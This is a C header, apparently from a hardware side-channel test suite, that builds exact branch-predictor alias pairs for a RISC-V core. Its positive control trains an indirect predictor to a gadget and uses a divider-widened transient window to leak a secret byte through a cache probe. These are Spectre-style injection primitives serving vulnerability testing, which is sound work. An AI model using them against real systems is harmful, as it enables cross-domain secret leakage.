#ifndef __SC_ALIAS_H__
#define __SC_ALIAS_H__
/*
 * sc_alias.h: exact branch-site aliasing, independent of ASLR/link layout.
 *
 * Predictor hash geometry of the current preset (default-w4-l2).  The alias
 * deltas below are derived from it and are preset-specific: each injection
 * test validates its channel with a positive control and reports INCONCLUSIVE
 * if a future BPU revision changes the hash, rather than asserting a stale
 * alias.  On RV64, PcIsolation (rapt_bpu.sv, RAPT_BPU_PC_ISOLATION=1) adds the
 * VA MSB pc[PcW-1] as a tag bit to the BTB/ITT/TAGE/loop predictors, separating
 * the user (low-half) and kernel (high-half) prediction domains.  All deltas
 * below pair two low-half sites, so the MSB tag bit matches and the aliases
 * hold; cross-half (user->kernel) injection is isolated by design.
 *  - ITT: 32 entries, direct-mapped. idx = pc[5:1]^fold[4:0],
 *    tag = pc[14:6]^fold[13:5] (rapt_bpu.sv, IttIdxBits=5, IttTagBits=9),
 *    where fold = ghr[13:0]^ghr[27:14] (rapt_predict_history.sv).  A 16 KiB
 *    delta flips pc[14] and misses the tag.  A 32 KiB delta leaves pc[14:1]
 *    unchanged, so the two JALRs are exact aliases when the fold matches
 *    (sc_hist_prime canonicalizes ghr[27:0]).  Redirect also needs a BTB INDR
 *    tag match (rapt_bpu.sv), so the victim site must have been executed.
 *  - BTB: 128 sets (BTB_SIZE=512, 4 ways), index pc[7:1]^pc[14:8]; 32 KiB
 *    stride hits the same set (capacity conflict).  The tag is a 9-bit XOR
 *    fold of pc[16:8], pc[25:17], ...; bits 15 AND 24 land in the same fold
 *    position and cancel, so flipping both => delta 0x1008000 (~16 MiB) is an
 *    exact index+tag alias, Linux-only.
 *  - TAGE: hashes pc[ReadPcMsb:1], ReadPcMsb = max(BIM_LEN, IDX_LEN+8)
 *    (rapt_bpu_tage.sv, HashTagLen3=8).  On default-w4-l2 (BIM_LEN=10,
 *    IDX_LEN=10) ReadPcMsb=18, so a full index+tag alias needs pc[18:1]
 *    unchanged => 512 KiB (0x80000).  The bimodal base alone aliases at
 *    2 KiB: its index mixes pc[10:1] with pc[18:12] (both unchanged by a
 *    bit-11 delta) while the tagged-table tags flip, leaving bimodal the
 *    provider.  A smaller ReadPcMsb preset only widens the alias set, so
 *    0x80000 stays a full alias.
 *  - Loop predictor: idx pc[5:1]^pc[10:6], tag pc[15:6] (LoopIdxBits=5,
 *    LoopTagBits=10) => alias at 64 KiB, and 2 MiB also aliases.
 *
 * Stub templates are assembler-generated and copied into one arena at
 * offsets 0 and delta, so the relative PC is exact regardless of where the
 * arena lands.  Under pk (no mmap exec arena) a pre-spaced .text blob
 * supplies the primary 32 KiB ITT/BTB-set pair; larger deltas report SKIP.
 */

#include "sc_common.h"

#define SC_DELTA_ITT 0x8000u        /* 32 KiB: ITT exact + BTB same set */
#define SC_DELTA_TAGE 0x80000u      /* 512 KiB: full TAGE index+tag */
#define SC_DELTA_BIM 0x800u         /* 2 KiB: bimodal only */
#define SC_DELTA_LP 0x200000u       /* 2 MiB: loop predictor */
#define SC_DELTA_BTB_TAG 0x1008000u /* ~16 MiB: BTB exact index+tag */

typedef void (*sc_stub_fn)(void *);

/* Assembler-generated stub templates.  sc_itt_stub calls *(void**)a0 via an
 * indirect jalr (produces an INDR-typed BTB entry).  sc_cond_stub is a
 * data-dependent conditional branch for direction-predictor aliasing.
 *
 * The jalr links into t1, NOT ra: linking into ra would make the callee
 * return to the stub's own `ret`, which then jumps to itself (ra still holds
 * that address) -> infinite loop.  With t1 as the link, ra keeps the caller's
 * return address, so the callee's `ret` returns straight to the caller and
 * the stub's trailing `ret` is dead code.
 *
 * Transient-window widening: with EarlyBranchRecovery=1 (rapt_backend.sv) an
 * indirect misprediction flushes as soon as the jalr resolves, so a stub that
 * loads its target from a cached pointer (L1 hit) gives only a few-cycle
 * window -- too short for the gadget's dependent probe load to allocate L1,
 * which would mask a real ITT injection as a false negative.  Two chained
 * non-early-out divisions delay the jalr target: the divider (rapt_ieu_mul.sv)
 * early-outs |b|==1, so b=3 is used; a2=-1 (clz 0) vs b=3 (clz XLEN-2) gives
 * the maximal radix-8 iteration span (~21 iters each, ~42 cycles total).  The
 * quotient is xored to zero and back into t0 so the architectural target is
 * unchanged (t3==t0) but the jalr cannot resolve until the divider chain
 * completes, holding the wrong-path gadget open long enough to allocate L1
 * (the same stateless-divider technique spectre-v1 uses for its bound). */
#define SC_ITT_DELAY \
    "  li a1, 3\n" \
    "  li a2, -1\n" \
    "  divu t2, a2, a1\n" \
    "  divu t2, t2, a1\n" \
    "  xor t2, t2, t2\n" \
    "  xor t3, t0, t2\n" \
    "  jalr t1, t3\n" \
    "  ret\n"
__asm__(
    ".section .text.sc_stub,\"ax\",@progbits\n"
    ".balign 4\n"
    ".globl sc_itt_stub\n"
    "sc_itt_stub:\n"
#if __riscv_xlen == 64
    "  ld t0, 0(a0)\n"
#else
    "  lw t0, 0(a0)\n"
#endif
    SC_ITT_DELAY
    ".globl sc_itt_stub_end\n"
    "sc_itt_stub_end:\n"
    ".balign 4\n"
    ".globl sc_cond_stub\n"
    "sc_cond_stub:\n"
    "  beqz a0, 1f\n"
    "  addi a0, a0, 1\n"
    "1:\n"
    "  ret\n"
    ".globl sc_cond_stub_end\n"
    "sc_cond_stub_end:\n");

extern const uint8_t sc_itt_stub[];
extern const uint8_t sc_itt_stub_end[];
extern const uint8_t sc_cond_stub[];
extern const uint8_t sc_cond_stub_end[];

/* Canonical GHR for the ITT fold.  The ITT index and tag XOR a 14-bit history
 * fold = ghr[13:0] ^ ghr[27:14] (rapt_predict_history.sv, fold_of), so a
 * mismatch in ANY of ghr[27:0] silently kills cross-site injection.  Sixteen
 * calls to a noinline hop are thirty-two taken branches (jal + ret) and no
 * loop-exit not-taken, overwriting ghr[31:0] with a fixed pattern and thus
 * canonicalizing the whole fold window with margin.  An empty asm loop does
 * not: -O2 emits no branch at all. */
__attribute__((noinline, used))
static void sc_hist_hop(void) {
  asm volatile("" ::: "memory");
}

static inline void sc_hist_prime(void) {
  sc_hist_hop(); sc_hist_hop(); sc_hist_hop(); sc_hist_hop();
  sc_hist_hop(); sc_hist_hop(); sc_hist_hop(); sc_hist_hop();
  sc_hist_hop(); sc_hist_hop(); sc_hist_hop(); sc_hist_hop();
  sc_hist_hop(); sc_hist_hop(); sc_hist_hop(); sc_hist_hop();
}

typedef struct {
  sc_stub_fn a;
  sc_stub_fn b;
  void *arena;
  size_t span;
  int from_blob;
} sc_alias_t;

#if !defined(SC_POSIX_OS)
/* pk: pre-spaced .text pair at exactly SC_DELTA_ITT.  .space uses the
 * assembled stub size so site_b = site_a + 32768 exactly. */
__asm__(
    ".section .text.sc_alias,\"ax\",@progbits\n"
    ".balign 64\n"
    ".globl sc_alias_site_a\n"
    "sc_alias_site_a:\n"
#if __riscv_xlen == 64
    "  ld t0, 0(a0)\n"
#else
    "  lw t0, 0(a0)\n"
#endif
    SC_ITT_DELAY
    "sc_alias_pad:\n"
    ".space 32768 - (sc_alias_pad - sc_alias_site_a)\n"
    ".globl sc_alias_site_b\n"
    "sc_alias_site_b:\n"
#if __riscv_xlen == 64
    "  ld t0, 0(a0)\n"
#else
    "  lw t0, 0(a0)\n"
#endif
    SC_ITT_DELAY);
extern const uint8_t sc_alias_site_a[];
extern const uint8_t sc_alias_site_b[];
#endif

/* Build an alias pair at the requested delta.  Returns 0 on success, -1 if
 * the environment cannot supply it (caller should report SKIP). */
static inline int sc_alias_make(sc_alias_t *al, uint32_t delta,
                                const uint8_t *stub, size_t stub_len) {
  memset(al, 0, sizeof(*al));
#if defined(SC_POSIX_OS)
  size_t span = (size_t)delta + SC_PAGE_BYTES;
  void *p = sc_exec_alloc(span);
  if (!p)
    return -1;
  memcpy(p, stub, stub_len);
  memcpy((uint8_t *)p + delta, stub, stub_len);
  if (sc_exec_publish(p, span) != 0) {
    sc_exec_free(p, span);
    return -1;
  }
  al->a = (sc_stub_fn)p;
  al->b = (sc_stub_fn)((uint8_t *)p + delta);
  al->arena = p;
  al->span = span;
  return 0;
#else
  (void)stub;
  (void)stub_len;
  if (delta == SC_DELTA_ITT) {
    al->a = (sc_stub_fn)sc_alias_site_a;
    al->b = (sc_stub_fn)sc_alias_site_b;
    al->from_blob = 1;
    return 0;
  }
  return -1;
#endif
}

static inline void sc_alias_free(sc_alias_t *al) {
#if defined(SC_POSIX_OS)
  if (al->arena)
    sc_exec_free(al->arena, al->span);
#else
  (void)al;
#endif
  al->arena = NULL;
}

static inline size_t sc_itt_stub_len(void) {
  return (size_t)(sc_itt_stub_end - sc_itt_stub);
}

static inline size_t sc_cond_stub_len(void) {
  return (size_t)(sc_cond_stub_end - sc_cond_stub);
}

/* Injection-fires positive control (same-site indirect misprediction).  Trains
 * one site's ITT entry to `gadget` (which touches probe[expect*stride]), then
 * triggers the SAME site with architectural target `benign`: the ITT predicts
 * `gadget`, the jalr resolves to `benign`, and the wrong-path gadget transiently
 * allocates probe[expect] in L1 before EarlyBranchRecovery flushes.  Because
 * train and trigger are the same PC, no cross-site aliasing is involved, so a
 * hit certifies the ITT-redirect + transient-window machinery itself.  The
 * caller sets leak_index=0 and expect=secret_str[0] so the gadget touches the
 * expected index.  Returns sc_pos_ok; a 0 here means injection is broken (the
 * test must report INCONCLUSIVE, not NOT_VULNERABLE).  The divider-widened stub
 * (SC_ITT_DELAY) holds the window open; without it this control would fail on a
 * core that is actually vulnerable, exposing a short-window false negative. */
static inline int sc_inject_pos_l1(sc_stub_fn site, void (*gadget)(void),
                                   void (*benign_fn)(void), uint8_t *probe,
                                   const sc_geom_t *g, int expect, uint32_t R) {
  void *tgt = (void *)gadget;
  void *ben = (void *)benign_fn;
  sc_score_t s;
  sc_score_reset(&s);
  for (uint32_t r = 0; r < R; r++) {
    sc_evict_capacity(g);
    sc_fence();
    sc_hist_prime();
    site(&tgt); /* populate BTB INDR entry, start training ITT to gadget */
    for (int t = 0; t < 30; t++) {
      sc_hist_prime();
      site(&tgt);
    }
    sc_evict_l1_line(&probe[(uintptr_t)expect * SC_PROBE_STRIDE], g);
    sc_hist_prime();
    site(&ben); /* ITT predicts gadget, actual benign -> transient redirect */
    sc_fence();
    sc_probe_array_pos_l1(probe, g, &s, 0x1000 + r, expect);
    s.rounds++;
  }
  return sc_pos_ok(&s, expect, R);
}

#endif /* __SC_ALIAS_H__ */